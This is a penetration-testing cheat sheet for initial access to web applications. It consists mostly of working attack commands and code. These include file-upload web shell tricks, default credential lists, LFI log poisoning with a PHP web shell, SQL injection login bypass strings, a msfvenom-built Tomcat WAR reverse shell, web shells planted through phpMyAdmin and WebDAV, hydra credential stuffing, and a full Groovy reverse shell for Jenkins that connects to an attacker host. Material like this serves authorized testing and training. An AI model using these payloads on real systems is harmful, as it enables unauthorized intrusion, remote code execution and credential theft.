Web Application Initial Access

> [!EXAMPLE] Web Exploitation Vectors
```bash
# File upload bypass → web shell
# Upload shell.php renamed as shell.php.jpg or shell.phtml
# Check if content-type validation only (change to image/jpeg in Burp)
# Look for the upload directory after uploading

# Default credentials to always try
# admin:admin, admin:password, admin:123456, root:root
# admin:(blank), test:test, guest:guest
# Check application-specific defaults: https://github.com/ihebski/DefaultCreds-cheat-sheet

# LFI → RCE (log poisoning)
# 1. Inject PHP into a log file via User-Agent or SSH banner:
ssh '<?php system($_GET["cmd"]); ?>'@<IP>
# 2. Include the log file via LFI:
curl "http://<IP>/page.php?file=/var/log/auth.log&cmd=id"

# SQLi auth bypass
# Username: admin'--
# Username: ' OR 1=1--
# Username: admin'#  (MySQL)

# Tomcat Manager – deploy WAR shell (if default/weak creds)
msfvenom -p java/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f war -o shell.war
curl -u admin:admin -T shell.war "http://<IP>:8080/manager/text/deploy?path=/shell&update=true"
curl http://<IP>:8080/shell/   # Trigger shell

# GitLab – RCE (CVE-2021-22205 – file upload via ExifTool)
# Affects GitLab CE/EE < 13.10.3
curl -X POST http://<IP>/users/sign_in -d 'user[login]=root&user[password]=<pass>'
# Then exploit via file upload endpoint

# phpMyAdmin – RCE via SQL
# If phpmyadmin accessible with valid creds:
# SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';
curl "http://<IP>/shell.php?cmd=id"

# WebDAV file upload → ASPX/PHP shell
curl -X PUT http://<IP>/shell.aspx -d @shell.aspx -u user:pass
curl -X MOVE --header 'Destination:http://<IP>/shell.aspx' http://<IP>/shell.txt -u user:pass

# Credential stuffing from database dumps
# Build credential list: email:password pairs
hydra -C credential_pairs.txt http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

> [!EXAMPLE] Jenkins Script Console – Groovy RCE
```groovy
// Jenkins Script Console – Groovy RCE (if admin access)
// Navigate to: Manage Jenkins → Script Console
def cmd = "id".execute()
println cmd.text

// Reverse shell:
String host="<IP>"; int port=4444;
String cmd2="/bin/bash"; Process p=new ProcessBuilder(cmd2).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);}
```
```